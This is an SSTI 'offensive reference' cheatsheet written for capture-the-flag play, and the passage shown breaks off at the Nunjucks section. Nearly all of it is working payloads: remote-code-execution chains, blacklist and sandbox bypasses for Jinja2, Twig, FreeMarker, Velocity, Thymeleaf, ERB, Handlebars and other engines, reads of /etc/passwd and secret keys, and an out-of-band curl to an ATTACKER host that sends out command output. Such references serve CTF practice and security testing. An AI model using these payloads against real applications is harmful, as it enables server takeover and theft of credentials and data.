# SSTI Master Cheatsheet — CTF Edition
> Full offensive reference · Every engine · Every bypass · Every trick

---

## TABLE OF CONTENTS
1. [Detection & Fingerprinting](#1-detection--fingerprinting)
   - 1.1 Universal Probes
   - 1.2 Decision Tree
   - 1.3 Error-Based Fingerprinting
   - 1.4 Blind / Boolean Detection
2. [Jinja2 / Flask (Python)](#2-jinja2--flask-python)
   - 2.1 Basic RCE Chain
   - 2.2 Subclass Index Hunting
   - 2.3 Alternative Object Entry Points
   - 2.4 RCE One-Liners (clean environment)
   - 2.5 Config / Secret Key Leak
3. [Jinja2 Hardened Bypass — The Full Arsenal](#3-jinja2-hardened-bypass--the-full-arsenal)
   - 3.1 Underscore Blacklisted
   - 3.2 Dot Notation Blacklisted
   - 3.3 Brackets Blacklisted
   - 3.4 Quotes Blacklisted
   - 3.5 Keywords Blacklisted (class/mro/subclasses/import/os)
   - 3.6 Numbers Blacklisted
   - 3.7 Spaces Blacklisted
   - 3.8 `{{` / `}}` Blacklisted
   - 3.9 `request` Blacklisted
   - 3.10 Everything Blacklisted (Nuclear bypass)
   - 3.11 Sandbox Escape (restricted Jinja2 env)
   - 3.12 Double Render / Template Injection via Concatenation
4. [Tornado (Python)](#4-tornado-python)
5. [Mako (Python)](#5-mako-python)
6. [Django Template Language](#6-django-template-language)
7. [Twig (PHP)](#7-twig-php)
   - 7.1 Basic Detection & RCE
   - 7.2 Twig Sandbox Bypass
   - 7.3 Twig — Custom Object Exploitation
8. [Smarty (PHP)](#8-smarty-php)
9. [Volt / Blade (PHP)](#9-volt--blade-php)
10. [Pebble / Thymeleaf / Jinjava (Java)](#10-pebble--thymeleaf--jinjava-java)
11. [FreeMarker (Java)](#11-freemarker-java)
    - 11.1 Basic RCE
    - 11.2 No-Quote RCE (lower_abc trick)
    - 11.3 Sandbox Bypass (< 2.3.30)
12. [Velocity (Java)](#12-velocity-java)
    - 12.1 Basic RCE
    - 12.2 Without ClassTool plugin
13. [Groovy (Java — Jenkins)](#13-groovy-java--jenkins)
14. [ERB (Ruby)](#14-erb-ruby)
15. [Slim / Liquid (Ruby)](#15-slim--liquid-ruby)
16. [Pug / Jade (Node.js)](#16-pug--jade-nodejs)
17. [Handlebars / Nunjucks / EJS (Node.js)](#17-handlebars--nunjucks--ejs-nodejs)
18. [Razor Pages (.NET)](#18-razor-pages-net)
19. [Go Templates](#19-go-templates)
20. [Blind SSTI — Full Methodology](#20-blind-ssti--full-methodology)
21. [Context Escape Patterns](#21-context-escape-patterns)
22. [CTF-Specific Hard Challenges & Creative Tricks](#22-ctf-specific-hard-challenges--creative-tricks)
    - 22.1 Hard Blacklist Scenarios (real CTF patterns)
    - 22.2 Multi-Stage / Chained SSTI
    - 22.3 SSTI via Non-Obvious Sinks
    - 22.4 SSTI + Other Vulns
    - 22.5 Flag Extraction When No Shell
23. [Quick Reference — Polyglots & One-Liners](#23-quick-reference--polyglots--one-liners)
24. [Tooling Commands](#24-tooling-commands)

---

## 1. Detection & Fingerprinting

### 1.1 Universal Probes

Inject these into every user-controlled field (GET/POST params, headers, cookies, JSON values, GraphQL, filename, email, etc.)

```
{{7*7}}          → Jinja2/Twig: 49
${7*7}           → FreeMarker/Groovy: 49
#{7*7}           → Ruby ERB: 49
<%= 7*7 %>       → ERB/EJS: 49
{{7*'7'}}        → Jinja2: 7777777  | Twig: 49   ← DIFFERENTIATOR
${{7*7}}         → AngularJS CSTI (client-side, not server)
*{7*7}           → Thymeleaf: 49
@(7*7)           → Razor: 49
#{7*7}           → Mako: ??? (depends)
${7*7}           → Velocity/Nunjucks
{{= 7*7}}        → Dust.js
```

**Differentiation probe:** `{{7*'7'}}`
- Returns `7777777` → **Jinja2**
- Returns `49` → **Twig**
- Returns nothing/error → other engine

### 1.2 Decision Tree (Kettle method)

```
                    Probe: ${{7*7}}
                      ↓
              renders 49?
           YES → Jinja2 / Twig
           NO  ↓
           Probe: {{7*7}}
           YES → Jinja2 / Twig / Nunjucks
           NO  ↓
           Probe: #{7*7}
           YES → Ruby ERB or Mako
           NO  ↓
           Probe: ${7*7}
           YES → FreeMarker / Groovy / Velocity
           NO  ↓
           Probe: <%= 7*7 %>
           YES → ERB / EJS / ASP
           NO  → Custom engine or not injectable
```

### 1.3 Error-Based Fingerprinting

Send intentionally broken syntax and read the error:

```
{{}}        → "Unexpected end of template"  → Jinja2
{%invalid%} → "Unknown tag 'invalid'"       → Jinja2
${"".x}     → "freemarker.template..."      → FreeMarker
#{invalid}  → stack trace with com.sun...   → Groovy/Thymeleaf
<%= x %>    → NameError: x                  → Ruby ERB
@(x)        → CS error / MVC exception     → Razor
```

### 1.4 Blind / Boolean Detection

```
# Boolean — inject in a position that affects response (display/error/redirect)
{{7*7==49}}   → True → renders "True" or changes page behavior
{{7*7==50}}   → False

# Time-based (Python/Jinja2)
{{lipsum.__globals__.__builtins__.__import__('time').sleep(5)}}

# DNS OOB
{{''.__class__.__mro__[1].__subclasses__()[XXX](['nslookup','YOUR.burpcollaborator.net'],stdout=-1).communicate()}}
```

---

## 2. Jinja2 / Flask (Python)

### 2.1 Basic RCE Chain

The MRO chain: `'' → str → object → [all subclasses]`  
Goal: reach `subprocess.Popen` or `os.popen`

**Step 1 — Confirm injection & find object class:**
```
{{''.__class__}}                          → <class 'str'>
{{''.__class__.__mro__}}                  → (<class 'str'>, <class 'object'>)
{{''.__class__.__mro__[1].__subclasses__()}}   → all loaded subclasses
```

**Step 2 — Find your gadget class index:**
```python
# Run locally to find index:
import subprocess
[i for i, c in enumerate(''.__class__.__mro__[1].__subclasses__()) 
 if 'Popen' in c.__name__]
```

**Common useful class indices (vary by Python version / imports):**
```
# These shift depending on what's imported — always verify dynamically
''.__class__.__mro__[1].__subclasses__()[XXX]
→ subprocess.Popen   → RCE
→ os._wrap_close     → os module via __init__.__globals__
→ _io.FileIO         → file read
→ warnings.catch_warnings → access to __builtins__
→ codecs.IncrementalDecoder → access to module
```

**Step 3 — Dynamic index finding (CTF gold):**
```
# Get all subclass names in one shot (filter in response)
{{''.__class__.__mro__[1].__subclasses__()|map(attribute='__name__')|list}}

# Find Popen specifically:
{{''.__class__.__mro__[1].__subclasses__()|selectattr('__name__','equalto','Popen')|list}}
```

**Step 4 — Execute command:**
```
# Via subprocess.Popen (index varies, e.g. 258, 300, 363, etc.)
{{''.__class__.__mro__[1].__subclasses__()[258](['id'],stdout=-1).communicate()}}
{{''.__class__.__mro__[1].__subclasses__()[258]('id',shell=True,stdout=-1).communicate()}}

# Pipe-friendly version
{{''.__class__.__mro__[1].__subclasses__()[258]('id',shell=True,stdout=-1).communicate()[0].decode()}}
```

### 2.2 Subclass Index Hunting — Dynamic Approach

```
# Enumerate all subclasses — find subprocess, os, etc.
{% for c in ''.__class__.__mro__[1].__subclasses__() %}
  {% if 'Popen' in c.__name__ %}{{c}}{% endif %}
{% endfor %}

# Using select filter
{{''.__class__.__mro__[1].__subclasses__()|select('string')|list}}

# Direct search for catch_warnings (reliable across versions):
{% for x in ().__class__.__base__.__subclasses__() %}
  {%if hasattr(x,'_module')%}
    {%if x._module.__name__ =='warnings'%}
      {{x()._module.__builtins__['__import__']('os').popen('id').read()}}
    {%endif%}
  {%endif%}
{% endfor %}
```

### 2.3 Alternative Object Entry Points

```
# Different starting objects that reach the same object base:
{{().__class__.__mro__[1].__subclasses__()}}       # tuple
{{[].__class__.__mro__[1].__subclasses__()}}        # list
{{{}.__class__.__mro__[1].__subclasses__()}}        # dict
{{true.__class__.__mro__[1].__subclasses__()}}      # bool
{{(1).__class__.__mro__[1].__subclasses__()}}       # int
{{(1.1).__class__.__mro__[1].__subclasses__()}}     # float

# Flask-specific globals available in template context:
{{config}}                             # Flask config (may contain SECRET_KEY)
{{request}}                            # HTTP request object
{{session}}                            # Session data
{{g}}                                  # Flask g object
{{url_for}}                            # url_for function → __globals__
{{get_flashed_messages}}               # function → __globals__
{{lipsum}}                             # Jinja2 built-in → __globals__
{{cycler}}                             # built-in → __init__.__globals__
{{joiner}}                             # built-in
{{namespace}}                          # built-in

# Via request.application:
{{request|attr('application')|attr('__globals__')|attr('__getitem__')('__builtins__')|attr('__getitem__')('__import__')('os')|attr('popen')('id')|attr('read')()}}

# Via lipsum (reliable in Flask):
{{lipsum.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{lipsum.__globals__['os'].popen('id').read()}}
{{lipsum.__globals__['__builtins__']['__import__']('os').popen('id').read()}}

# Via url_for:
{{url_for.__globals__.__builtins__.__import__('os').popen('id').read()}}

# Via get_flashed_messages:
{{get_flashed_messages.__globals__.__builtins__.__import__('os').popen('id').read()}}

# Via cycler (common CTF):
{{cycler.__init__.__globals__.os.popen('id').read()}}
```

### 2.4 RCE One-Liners (Clean Environment)

```python
# Shortest paths to RCE when nothing is blocked:

# 1. lipsum path (most reliable Flask):
{{lipsum.__globals__['os'].popen('id').read()}}

# 2. cycler:
{{cycler.__init__.__globals__.os.popen('id').read()}}

# 3. config (if from_pyfile is available — write file then load):
{{''.__class__.__mro__[1].__subclasses__()[40]('/tmp/x.py','w').write("import os\nos.system('id')\n")}}
{{config.from_pyfile('/tmp/x.py')}}

# 4. subprocess via subclasses:
{{''.__class__.__mro__[1].__subclasses__()[XXX](['cat','/flag'],stdout=-1).communicate()[0]}}

# 5. __import__ via builtins:
{{().__class__.__mro__[1].__subclasses__()[133].__init__.__globals__['__builtins__']['__import__']('os').popen('id').read()}}
# index 133 = _frozen_importlib._ModuleLock (example)

# Read file (without os):
{{().__class__.__mro__[1].__subclasses__()[X]('/etc/passwd').read()}}
# X = index of file class (open/io/FileIO)
```

### 2.5 Config / Secret Key Leak

```
{{config}}                         # Full Flask config dump
{{config.items()}}
{{config.__class__.__init__.__globals__['os'].environ}}   # Env vars
{{self.__dict__}}
{{self._TemplateReference__context.config}}
```

---

## 3. Jinja2 Hardened Bypass — The Full Arsenal

### 3.1 Underscore `_` Blacklisted

```
# Use attr() filter instead of dot notation for dunder methods:
{{()|attr('__class__')}}
→ replace with:
{{()|attr('\x5f\x5fclass\x5f\x5f')}}    # hex escape
{{()|attr('\137\137class\137\137')}}     # octal escape

# Using request.args to pass underscores as GET params:
# URL: /page?c={{()|attr(request.args.cl)}}&cl=__class__
{{()|attr(request.args.cl)}}

# Using request.values:
{{()|attr(request.values.cl)}}

# Concat trick (if concat isn't filtered):
{{'_'+'_'+'class'+'_'+'_'}}   → not directly callable as attr, but:
{{()|attr('_'*2+'class'+'_'*2)}}

# format() trick:
{{()|attr('%s%sclass%s%s'|format('_','_','_','_'))}}

# Using Jinja2 variables:
{% set u = '_' %}{{()|attr(u*2+'class'+u*2)}}
```

### 3.2 Dot Notation Blacklisted

```
# attr() filter replaces dot access:
{{''.__class__}}  →  {{''|attr('__class__')}}

# Bracket notation:
{{'']['__class__']}}     → same as ''.__class__
{{()['__class__']}}

# getattr via builtins:
# Once you have builtins access, use getattr() directly
```

### 3.3 Brackets `[]` Blacklisted

```
# attr() replaces []:
{{''.__class__.__mro__[1]}}  →  {{''.__class__.__mro__|attr('__getitem__')(1)}}

# __getitem__ as filter:
{{''|attr('__class__')|attr('__mro__')|attr('__getitem__')(1)}}

# pop() to index:
# Can't pop arbitrary index without brackets though — use attr chain

# For list indexing, use Jinja2's first/last/random:
{{''.__class__.__mro__|first}}          # index 0
{{''.__class__.__mro__|last}}           # last
{{''.__class__.__mro__|list|first}}
```

### 3.4 Quotes `'` and `"` Blacklisted

```
# Use request.args to pass strings:
# URL: /page?x={{lipsum[request.args.a][request.args.b]('id').read()}}&a=__globals__&b=os

# Use chr() to build strings:
{% set a = namespace(s='') %}
{% for c in [111,115] %}{% set a.s = a.s + (lipsum|string)[0].__class__(c|chr) %}{% endfor %}
# But chr requires calling...

# Use Jinja2's string construction from existing chars in context:
# Get chars from lipsum/other globals:
{{lipsum|string}}    → "Generator ..."
# Extract char by index: {{(lipsum|string)[0]}}

# Build "os" from available strings:
# 'o' from 'popen'[1], 's' from 'os'[1]... if those are accessible

# Use format string without quotes:
{% set x=request.args.x %}{{x|attr(x)}}   # pass x=__class__ in GET

# Encode strings via other means:
# base64 decode: (but need b64decode call, which needs string access)
# Use dict keys: {{'os':1}.keys()|list|first}  → 'os'
```

### 3.5 Keywords Blacklisted

When `class`, `mro`, `subclasses`, `import`, `os`, `popen`, `builtins`, etc. are filtered:

```
# String splitting / joining to rebuild keyword:
{{''['__cla'+'ss__']}}
{{''|attr('__cla'+'ss__')}}
{{''|attr('__c'+'la'+'ss__')}}

# Reverse:
{{''|attr('__ssalc__'[::-1])}}       # '__ssalc__' reversed = '__class__'
{{''|attr('__ssalc__'|reverse)}}     # Jinja2 reverse filter

# Replacing chars:
{{''|attr('__xlass__'|replace('x','c'))}}

# Upper/lower (if case-insensitive blacklist):
{{''|attr('__CLASS__'|lower)}}

# request.args exfiltration (most reliable):
# URL: ?a=__class__&b=__mro__&c=__subclasses__
{{''|attr(request.args.a)|attr(request.args.b)|attr(request.args.c)()}}

# format trick:
{{''|attr('{0}{1}{2}{3}{4}{5}{6}{7}{8}{9}'.format('_','_','c','l','a','s','s','_','_',''))}}

# Unicode normalization (Python's str() is unicode-aware):
{{''|attr('\u005f\u005fclass\u005f\u005f')}}   # \u005f = _
```

### 3.6 Numbers Blacklisted (`0-9`)

```
# Build numbers from expressions:
{{()|count}}                    → 0
{{(1).__add__(1)}}             → but 1 is blocked...

# Get 0 from empty tuple count:
{% set zero = ()|count %}      → 0
{% set one = (zero+zero+zero+zero+zero+zero+zero).__add__(zero) %}  # nope, still 0

# True = 1, False = 0 in Python:
{{True}}        → True (integer 1)
{{False}}       → False (integer 0)
{{True+True}}   → 2
{{True+True+True}} → 3
# Build any number:
{% set x = (True+True+True+True+True+True+True+True) %}  # 8

# Get length of known strings:
{{('a'|length)}}   → 1
{{('aa'|length)}}  → 2

# Use list indices with True/False:
{{''.__class__.__mro__[True]}}   # index 1 = object
{{''.__class__.__mro__[False]}}  # index 0 = str

# Jinja2 range():
{{range(True+True+True)|list|last}}  → 2
```

### 3.7 Spaces Blacklisted

```
# Jinja2 allows newlines and tabs in expressions:
{{''.__class__
.__mro__[1]}}

# Use Jinja2 comment as space-like separator (in some parsers):
{{''/*.__class__*/.__mro__}}   # C-style not valid in Jinja2

# Parentheses often replace spaces in conditionals:
# But spaces are needed between keywords...

# Tab character:
{{''.%09__class__}}   # %09 = tab (URL encoded, decoded by server)

# Newline in URL param:
{{''.__class__%0a.__mro__}}    # %0a decoded before reaching Jinja2?

# Use |attr() to avoid spaces in attribute access entirely:
{{''|attr('__class__')|attr('__mro__')|attr('__getitem__')(1)|attr('__subclasses__')()}}
```

### 3.8 `{{` and `}}` Blacklisted

```
# Use block tags {% %} for execution:
{% print(lipsum.__globals__['os'].popen('id').read()) %}

# Use raw Jinja2 print tag:
{%print(lipsum.__globals__.os.popen('id').read())%}

# Use set + print:
{% set x = lipsum.__globals__['os'].popen('id').read() %}{{x}}
# But {{x}} still uses {{ }}...

# Use {%- -%} (whitespace control tags):
{%-set x=lipsum.__globals__['os'].popen('id').read()-%}{%-print(x)-%}

# Multi-field concatenation trick (from CTF writeups):
# If the app concatenates multiple input fields BEFORE rendering:
# Field1: {    Field2: {config}}    → combined: {{config}}
# Send {{ and }} split across different inputs that get joined server-side

# If template is rendered in EMAIL context (blind SSTI):
# Combine across filename + extension: payload{{ + }}uation.csv
```

### 3.9 `request` Blacklisted

```
# Alternative context variables:
{{config}}                    # still often available
{{g}}                         # Flask g
{{namespace}}                 # Jinja2 built-in
{{cycler}}                    # Jinja2 built-in
{{joiner}}                    # Jinja2 built-in
{{lipsum}}                    # Jinja2 built-in
{{get_flashed_messages}}      # Flask built-in

# Via lipsum globals (most reliable when request blocked):
{{lipsum.__globals__['os'].popen('id').read()}}

# If lipsum also blocked → use cycler:
{{cycler.__init__.__globals__['os'].popen('id').read()}}
```

### 3.10 Everything Blacklisted — Nuclear Bypass

Based on real CTF (PWNSEC "Jinja Master") with blacklist of: `init globals builtins import os popen read request application TemplateReference cycler joiner namespace lipsum getitem config for eval flashed range class mro subclasses attr chr format args values form cookies headers 0123456789 '"` / `\` / `.` / `_` / `[` / `]` / `{{` / `}}`

```
# Strategy: use {%print%} with block-based payload

# If block() function available (Jinja2 sandbox):
{%block X%}id{%endblock%}{%set cmd=block('X')%}{%set r=lipsum|...(cmd)%}

# Tplmap / SSTImap to auto-fuzz remaining attack surface

# Last resort: break sanitizer by splitting tokens across fields
# that get concatenated before rendering (see §3.12)

# If ONLY numbers and letters remain:
# Build payload from chars in Jinja2 special globals:
# lipsum|string → 'Generator object ...' → extract chars by position
# Then concat to build 'os', 'popen', etc.

# Example: build 'o' from lipsum string chars:
{% set ns=namespace(r='') %}
{% for c in [lipsum|string][False] %}
  {% if c == 'o' %}{% set ns.r = ns.r + c %}{% endif %}
{% endfor %}
# tedious but works for char extraction
```

### 3.11 Sandbox Escape (Restricted Jinja2 Environment)

When running in `jinja2.sandbox.SandboxedEnvironment`:

```
# Sandboxed env blocks unsafe attribute access
# But these still work in some versions:

# Via format string abuse:
{{('%c'*2%(95,95)+'class'+'%c'*2%(95,95))|format}}   # build __class__

# Via Jinja2 internals:
{{namespace.__init__.__globals__['__builtins__']['eval']('__import__("os").popen("id").read()')}}

# If format is available but class/mro not:
{{'%s'|format(config)}}   # may leak config

# Via cycler init globals (sandbox often misses this):
{{cycler.__init__.__globals__.__builtins__.__import__('os').system('id')}}

# Indirect via compile + eval:
{{compile('import("os").popen("id").read()', '', 'eval')}}
# compile() needs eval... which needs builtins access

# Via _TemplateReference in older versions:
{{self._TemplateReference__context['config']}}
```

### 3.12 Double Render / Concatenation Trick

When the app joins multiple inputs then renders the result as a template:

```python
# Server code (vulnerable pattern):
full_content = name + surname + email   # all user inputs
rendered = jinja2.Template(full_content).render(...)

# Attack: distribute payload across fields
# name    = "{{"
# surname = "config"
# email   = "}}"
# Result  = "{{config}}" → renders config object
```

Real CTF example (Root-Me "Blind SSTI Filters Bypass"):
```
# name     = "{"           (half of {{)
# surname  = "{config"     (completes {{ and adds payload)
# birthday = "}}"          (closing tag)
# Combined filename: {{config}}
```

---

## 4. Tornado (Python)

```
# Tornado uses {% %} and {{ }} similar to Jinja2 but different internals

# Basic execution:
{%import os%}{{os.system('id')}}
{% import os %}{{os.popen('id').read()}}

# Module import:
{{__import__('os').popen('id').read()}}

# Handler globals access:
{{handler.settings}}                      # may contain secret_key, db creds
{{handler.settings['cookie_secret']}}     # common CTF goal

# Full RCE:
{%import subprocess%}{{subprocess.check_output(['id'])}}

# File read:
{%import os%}{{open('/etc/passwd').read()}}
```

---

## 5. Mako (Python)

```
# Standard execution:
${7*7}
${__import__('os').popen('id').read()}

# Expression block:
<%
  import os
  x = os.popen('id').read()
%>
${x}

# Python block:
<%!
  import os
%>
${os.popen('id').read()}

# Via text tag:
<%text>
</%text>

# Def block for persistence:
<%def name="x()">
  ${__import__('os').popen('id').read()}
</%def>
${x()}
```

---

## 6. Django Template Language

Django's template language is intentionally limited — no arbitrary code execution by design. However:

```
# If DEBUG=True, error pages leak source code + variables
# Force a template error to see context

# Common sensitive variable leaks:
{{settings.SECRET_KEY}}
{{settings.DATABASES}}

# Django template tags (not RCE but info leak):
{% debug %}                    # dumps context variables
{{user}}                       # current user object
{{user.is_superuser}}

# If Python code is somehow injectable (custom tags/filters):
# Look for custom tags that call eval() or exec()

# DTL doesn't allow __class__ access by default (SecurityError)
# but attribute access on exposed objects works:
{{object.method.nested_attr}}

# Object traversal for leaked objects:
{{request.META}}               # HTTP headers, server info
{{request.META.HTTP_HOST}}
{{view}}                       # view function → may have __globals__

# Django + Jinja2 backend (django.template.backends.jinja2):
# Switches to full Jinja2 — all Jinja2 payloads apply
# Check: if {{ }} renders math → it's Jinja2 backend
```

---

## 7. Twig (PHP)

### 7.1 Basic Detection & RCE

```
# Detection:
{{7*7}}         → 49
{{7*'7'}}       → 49  (unlike Jinja2 which returns 7777777)
{{dump(app)}}   → Symfony app object dump

# Information gathering:
{{_self}}                         # Twig environment
{{_self.env}}
{{_context}}                      # all template variables
{{_context|keys|join(',')}}       # list variable names

# File read (if PHP functions available):
{{'/etc/passwd'|file_get_contents}}    # rare — not native Twig
{{include('/etc/passwd')}}

# Direct PHP function call via filter_var or other native:
# Twig filters map to PHP functions in some configs

# RCE via system() if callable:
{{['id']|map('system')|join}}          # Twig 1.x
{{['id','']|sort('system')}}           # alternative

# Twig 1.x (legacy — no sandbox):
{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}
{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}

# Twig 2.x/3.x standard:
{{['id']|map('shell_exec')|join}}
{{['/etc/passwd']|map('file_get_contents')|join}}
```

### 7.2 Twig Sandbox Bypass

```
# Intigriti CTF pattern — using block() + split() + map():
{%block X%}COMMAND_HERE{DELIMITER}system{%endblock%}
{%set y=block('X')|split('{DELIMITER}')%}
{{[y|first]|map(y|last)|join}}

# Practical example (run 'id'):
{%block X%}idINTIGRITIsystem{%endblock%}
{%set y=block('X')|split('INTIGRITI')%}
{{[y|first]|map(y|last)|join}}

# Via filter variable (no direct system call):
{%set f='system'%}{{['id']|map(f)|join}}

# getFilter trick (Twig 1.x):
{{_self.env.registerUndefinedFilterCallback('passthru')}}
{{_self.env.getFilter('id')}}
```

### 7.3 Twig — Custom Object Exploitation

```
# When custom PHP objects are exposed in template context:
{{_context}}                    # enumerate exposed objects
{{_context|keys|join}}

# Access PHP object methods:
{{someObject.dangerousMethod('arg')}}
{{someObject.getUser().setPassword('evil')}}

# If file object exposed:
{{fileManager.readFile('/etc/passwd')}}
{{fileManager.getStyleSheet('../../../etc/passwd')}}  # path traversal

# PHP object chain via Twig's attribute() function:
{{attribute(object, 'methodName', ['arg1'])}}
```

---

## 8. Smarty (PHP)

```
# Detection:
{$smarty.version}
{7*7}  → 49

# RCE:
{php}echo `id`;{/php}          # Smarty 2.x
{literal}{/literal}            # escape block

# Smarty 3+:
{system('id')}
{passthru('id')}

# Via math plugin:
{math equation='7*7'}          → 49

# Via {assign} + eval:
{assign var="x" value="`id`"}
{$x}

# Sandbox bypass (Smarty 4):
{$smarty.template_object->smarty->security_policy->allow_php_tag=true}
{php}system('id');{/php}

# Via {function}:
{function name="x"}{system('id')}{/function}{x}
```

---

## 9. Volt / Blade (PHP)

**Volt (Phalcon):**
```
{% set x = this.getDI().get('request') %}{{ x }}
{{ partial("path/to/file") }}
{{ constant("PHP_OS") }}
{{ dump(this) }}
```

**Blade (Laravel):**
```
# Blade is compiled to PHP — usually not directly injectable
# If user input reaches @php block:
@php system('id') @endphp
@php echo file_get_contents('/etc/passwd') @endphp

# Via {!! !!} (unescaped output — if controlled):
{!! system('id') !!}

# If Blade used as view with user-controlled template:
@eval('system("id")')   # not real Blade but shows the concept

# Blade template injection via component:
<x-{{ userInput }}></x-{{ userInput }}>  # may load arbitrary component
```

---

## 10. Pebble / Thymeleaf / Jinjava (Java)

**Pebble:**
```
{{7*7}}                                    → 49
{{"freemarker.template.utility.Execute"?new()("id")}}  # won't work - wrong engine
{{runtime.exec("id")}}                     # if runtime exposed
# Pebble has no direct RCE built-in; look for exposed Java objects
```

**Thymeleaf:**
```
# Thymeleaf is dangerous — Spring EL is available:
*{T(java.lang.Runtime).getRuntime().exec('id')}
${T(java.lang.Runtime).getRuntime().exec('id')}
*{T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec(T(java.lang.String).valueOf(new char[]{105,100})).getInputStream())}

# Thymeleaf SSTI (SpringBoot) — CVE pattern:
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x

# URL-encoded in path:
/path/__$%7bT(java.lang.Runtime).getRuntime().exec('id')%7d__::.x

# Complete with output:
__${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).useDelimiter('\\A').next()}__::.x
```

**Jinjava (Hubspot):**
```
{{7*7}}                     → 49 (same as Jinja2 syntax)
{{'a'.class.forName('java.lang.Runtime').getRuntime().exec('id')}}
{{'a'.getClass().forName('java.lang.Runtime').getMethod('exec',''.getClass()).invoke(''.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null),'id')}}
```

---

## 11. FreeMarker (Java)

### 11.1 Basic RCE

```
# Classic Execute class (FreeMarker < 2.3.30):
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("id")}

# Direct exec via ObjectConstructor:
<#assign ob="freemarker.template.utility.ObjectConstructor"?new()>
<#assign ec=ob("freemarker.template.utility.Execute")>
${ec("id")}

# Via JythonRuntime (if Jython available):
<#assign jy="freemarker.template.utility.JythonRuntime"?new()>
<@jy>import os; print os.system("id")</@jy>
```

### 11.2 No-Quote RCE (lower_abc trick — Ekoparty 2024 research)

FreeMarker's `lower_abc` converts integers to alphabet strings:
```
# lower_abc: 1→a, 2→b, ..., 26→z
# Build strings char by char without quotes:

# 'a' = 1?lower_abc
# 'b' = 2?lower_abc
# 'i' = 9?lower_abc
# 'd' = 4?lower_abc
# "id" = 9?lower_abc + 4?lower_abc

${9?lower_abc + 4?lower_abc}         → "id" (the string)
# Full RCE:
<#assign x="freemarker.template.utility.Execute"?new()>
${x(9?lower_abc+4?lower_abc)}        # executes "id"

# For longer commands: build each char via lower_abc then concat
```

### 11.3 Sandbox Bypass (< 2.3.30)

```
<#assign classloader=product.class.protectionDomain.classLoader>
<#assign owc=classloader.loadClass("freemarker.template.ObjectWrapper")>
<#assign dwf=owc.getField("DEFAULT_WRAPPER").get(null)>
<#assign ec=classloader.loadClass("freemarker.template.utility.Execute")>
${dwf.newInstance(ec,null)("id")}

# Via any exposed Java object (product = any template var):
<#assign cl=product.class.protectionDomain.classLoader>
<#assign rc=cl.loadClass("Runtime")>
${rc.getRuntime().exec("id")}
```

---

## 12. Velocity (Java)

### 12.1 Basic RCE

```
# With ClassTool plugin enabled:
$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")

# Direct (if Runtime is in context):
${Runtime.getRuntime().exec("id")}
```

### 12.2 Without ClassTool Plugin

```
#set($x='')
#set($rt=$x.class.forName('java.lang.Runtime'))
#set($chr=$x.class.forName('java.lang.Character'))
#set($str=$x.class.forName('java.lang.String'))
#set($ex=$rt.getRuntime().exec('id'))
$ex.waitFor()
#set($out=$ex.getInputStream())
#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end

# Shorter variant (if no output needed, OOB):
#set($s='')
#set($r=$s.class.forName('java.lang.Runtime').getRuntime().exec('curl http://ATTACKER/?x=$(id)'))

# Write file variant:
#set($s='')
#set($w=$s.class.forName('java.io.FileWriter'))
#set($fw=$w.getDeclaredConstructor($s.class.forName('java.lang.String')).newInstance('/tmp/pwned'))
#set($x=$fw.write('hacked'))
#set($y=$fw.close())
```

---

## 13. Groovy (Java — Jenkins)

```
# Jenkins script console (direct):
"id".execute().text
["id"].execute().text
"cat /flag".execute().text

# Full pipeline:
def cmd = "id"
def proc = cmd.execute()
proc.waitFor()
println proc.text

# If via template injection (Groovy template engine):
${7*7}
${"id".execute().text}
${"cat /etc/passwd".execute().text}
${['bash','-c','id'].execute().text}

# Groovy shell:
Eval.me('"id".execute().text')

# SpEL (Spring Expression Language) in Groovy context:
T(java.lang.Runtime).getRuntime().exec('id')
```

---

## 14. ERB (Ruby)

```
# Detection:
<%= 7*7 %>              → 49
#{7*7}                  → 49

# RCE:
<%= `id` %>
<%= system('id') %>
<%= IO.popen('id').read() %>
<%= eval('`id`') %>

# File read:
<%= File.open('/etc/passwd').read() %>
<%= IO.read('/flag') %>

# Environment:
<%= ENV %>
<%= ENV['SECRET'] %>

# Ruby exec:
<%= exec('id') %>
<%= spawn('id') %>
<%= require 'open3'; Open3.capture2('id')[0] %>

# If in Rails context:
<%= Rails.application.config %>
<%= Rails.root %>
```

---

## 15. Slim / Liquid (Ruby)

**Slim:**
```
= system('id')
= `id`
= File.read('/etc/passwd')
ruby:
  puts `id`
```

**Liquid (Shopify — sandboxed by design):**
```
# Liquid is intentionally restricted — no RCE by design
# Info leak targets:
{{settings.password}}
{{secret}}
{{shop.metafields.global.secret}}

# Logic probes (confirm injection):
{% assign x = 7 | times: 7 %}{{x}}   → 49

# File read NOT possible in standard Liquid
# Custom tags/filters are the attack surface — look for:
{% render 'file', path: '../../../etc/passwd' %}
```

---

## 16. Pug / Jade (Node.js)

```
# Detection (breaks on invalid syntax):
#{7*7}                    → 49

# Code execution (= executes JS):
- var x = require('child_process').execSync('id').toString()
= x

# Inline JS:
#{require('child_process').execSync('id').toString()}

# File read:
#{require('fs').readFileSync('/etc/passwd').toString()}

# Process env:
#{JSON.stringify(process.env)}

# Full one-liner:
-var x=require('child_process').execSync('id');
p= x
```

---

## 17. Handlebars / Nunjucks / EJS (Node.js)

**Handlebars:**
```
# Detection:
{{7*7}}               → 49 (but default Handlebars escapes HTML)

# RCE via prototype pollution / helper injection:
{{#with "constructor"}}
  {{#with split as |a|}}
    {{#with (a.constructor "return process.env")()}}
      {{@this}}
    {{/with}}
  {{/with}}
{{/with}}

# Handlebars SSTI to RCE (requires calling exec):
{{#with "s" as |string|}}
  {{#with "e" }}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').execSync('id').toString()"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

**Nunjucks:**
```
# Detection:
{{7*7}}      → 49

# RCE (Node.js globals accessible):
